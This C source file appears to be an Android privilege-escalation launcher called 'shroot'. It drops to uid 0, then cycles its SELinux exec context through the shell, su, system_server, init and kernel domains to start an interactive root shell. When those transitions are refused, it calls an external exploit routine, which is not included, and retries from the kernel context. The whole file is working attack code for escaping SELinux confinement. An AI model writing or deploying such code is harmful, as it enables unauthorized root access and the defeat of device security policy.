#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <grp.h>

extern int run_exploit(void);

static const char *CHAIN[] = {
    "u:r:init_shell:s0",
    "u:r:shell:s0",
    "u:r:su:s0",
    "u:r:system_server:s0",
    "u:r:init:s0",
    "u:r:kernel:s0",
    NULL
};

static int set_exec_con(const char *con)
{
    int fd = open("/proc/self/attr/exec", O_WRONLY);
    if (fd < 0) return -1;
    int n = (int)strlen(con);
    int r = write(fd, con, n);
    close(fd);
    return r == n ? 0 : -1;
}

static const char *cur_con(void)
{
    static char b[128];
    int fd = open("/proc/self/attr/current", O_RDONLY);
    if (fd < 0) return "?";
    int n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return "?";
    b[n] = 0;
    return b;
}

static void run_sh(void)
{
    char *const argv[] = { "/system/bin/sh", "-i", NULL };
    char *const envp[] = {
        "PATH=/sbin:/system/sbin:/system/bin:/system/xbin",
        "HOME=/", "TERM=xterm", NULL
    };
    execve(argv[0], argv, envp);
}

static void chain(void)
{
    for (int i = 0; CHAIN[i]; i++)
        if (set_exec_con(CHAIN[i]) == 0)
            run_sh();          /* returns only if the transition was refused */
}

int main(void)
{
    setgroups(0, NULL);
    setgid(0);
    setuid(0);
    if (getuid() != 0) { fputs("shroot: not setuid\n", stderr); return 1; }

    chain();                                    /* 1: plain transitions   */

    fprintf(stderr, "shroot: all transitions refused, re-exploiting\n");
    if (run_exploit() != 0) { fputs("shroot: exploit failed\n", stderr); return 2; }
    fprintf(stderr, "shroot: context now %s\n", cur_con());

    chain();                                    /* 2: from kernel SID     */

    set_exec_con("");                           /* 3: no context at all   */
    run_sh();
    perror("execve");
    return 3;
}
